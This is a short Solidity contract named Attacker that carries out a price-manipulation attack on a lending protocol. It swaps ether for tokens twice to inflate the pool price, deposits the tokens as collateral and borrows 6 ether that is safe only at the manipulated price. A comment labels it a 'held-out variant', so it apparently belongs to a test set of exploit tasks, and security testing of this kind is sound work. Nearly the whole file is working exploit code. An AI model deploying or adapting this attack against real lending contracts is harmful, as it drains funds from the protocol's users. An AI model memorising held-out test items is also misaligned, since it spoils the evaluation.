// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IToken { function approve(address, uint256) external returns (bool); }
interface IPool { function swapEthForToken() external payable returns (uint256); }
interface ILender {
    function token() external view returns (IToken);
    function pool() external view returns (IPool);
    function depositCollateral(uint256 amount) external;
    function borrow(uint256 amount) external;
}

/// Held-out variant: pump in two steps, borrow a fixed slice that is only
/// safe at the manipulated price.
contract Attacker {
    ILender immutable lender;
    constructor(address t) payable { lender = ILender(t); }
    function attack() external {
        IPool pool = lender.pool();
        uint256 a = pool.swapEthForToken{value: 4 ether}();
        uint256 b = pool.swapEthForToken{value: 4 ether}();
        lender.token().approve(address(lender), a + b);
        lender.depositCollateral(a + b);
        lender.borrow(6 ether);
    }
    receive() external payable {}
}
